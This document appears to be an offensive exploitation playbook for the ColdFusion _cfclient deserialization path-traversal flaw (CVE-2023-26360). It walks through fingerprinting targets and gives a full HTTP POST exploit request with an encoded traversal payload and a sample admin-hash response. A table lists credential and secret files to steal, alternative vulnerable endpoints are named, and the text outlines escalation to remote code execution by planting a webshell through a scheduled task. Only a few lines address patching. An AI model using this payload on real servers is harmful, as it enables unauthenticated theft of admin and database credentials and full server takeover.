# ColdFusion _cfclient Deserialization Path Traversal (Unauthenticated LFI to RCE)

## Overview

Adobe ColdFusion 2018 Update 15 and earlier, 2021 Update 5 and earlier — CVE-2023-26360. `_cfclient` param triggers deserialization where `classname` field in `_metadata` constructs file path relative to ColdFusion install dir. Inject `../` → read arbitrary files unauth.

**Severity:** P1 — unauth LFI → admin cred disclosure → RCE via scheduled task.

---

## Indicators of Vulnerability

| Signal | Example |
|--------|---------|
| URL paths with `/CFIDE/` | `/CFIDE/administrator/index.cfm` |
| `.cfm` or `.cfc` extensions | `/index.cfm`, `/api/service.cfc` |
| `/cf_scripts/` in page source | `<script src="/cf_scripts/scripts/...">` |
| `Server`/`X-Powered-By` headers | `Server: ColdFusion` |
| Admin panel | `/CFIDE/administrator/` |

Patched (2018 Update 16+, 2021 Update 6+) not vulnerable.

---

## Exploitation Methodology

1. Fingerprint ColdFusion using indicators
2. Locate CFC endpoint — CKEditor `iedit.cfc` most common; any CFC accepting `_cfclient=true`
3. POST with `_cfclient=true` + `_variables` containing traversal `classname`
4. Read `password.properties` (admin hash), pivot to datasource, mail, seed
5. Escalate to RCE — admin hash → auth admin panel → create scheduled task writing webshell

**Key trigger:** `_cfclient=true` activates deserialization with `classname` file resolution.
**Traversal format:** Forward slashes (`/`) even on Windows.

---

## Primary Exploit Request

```http
POST /cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/iedit.cfc?method=wizardHash&_cfclient=true&returnFormat=wddx&inPassword=foo HTTP/2
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

_variables=%7b%22_metadata%22%3a%7b%22classname%22%3a%22i/../lib/password.properties%22%7d%2c%22_variables%22%3a%5b%5d%7d
```

Decoded `_variables`:
```json
{
  "_metadata": {
    "classname": "i/../lib/password.properties"
  },
  "_variables": []
}
```

Response:
```
password=1B3C0648D519755588B7CE5BDBFD4A88E6C7998AF32309665E6966932720F3BA
```

---

## Files to Target via classname Traversal

| File | Path | Contents |
|------|------|----------|
| Admin password hash | `i/../lib/password.properties` | SHA-256 admin hash |
| Datasource config | `i/../lib/neo-datasource.xml` | DB connection strings, creds |
| Mail server | `i/../lib/neo-mail.xml` | SMTP creds |
| Runtime security | `i/../lib/neo-security.xml` | Security settings |
| Seed properties | `i/../lib/seed.properties` | Encryption seed |
| JVM config | `i/../bin/jvm.config` | JVM args, secrets |
| Web root | `i/../wwwroot/WEB-INF/web.xml` | Servlet mappings |

Adjust depth (`../../`) per CFC location.

**Alternative CFC endpoints:**
```
/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/iedit.cfc
/CFIDE/wizards/common/utils.cfc
/CFIDE/componentutils/cfcexplorer.cfc
```

---

## Key Takeaways

- **Unauth file disclosure** — no login/session
- **Admin cred theft** — hash crackable offline or pass-the-hash to admin panel
- **DB cred theft** — `neo-datasource.xml` exposes connection strings
- **Full server compromise via scheduled task RCE**
- `_cfclient=true` = key trigger; forward slashes in traversal even on Windows
- CISA KEV catalog (CVE-2023-26360) — actively exploited since at least March 2023
- Verify patch: 2018 Update 16+, 2021 Update 6+ not vulnerable (Adobe APSB23-25)
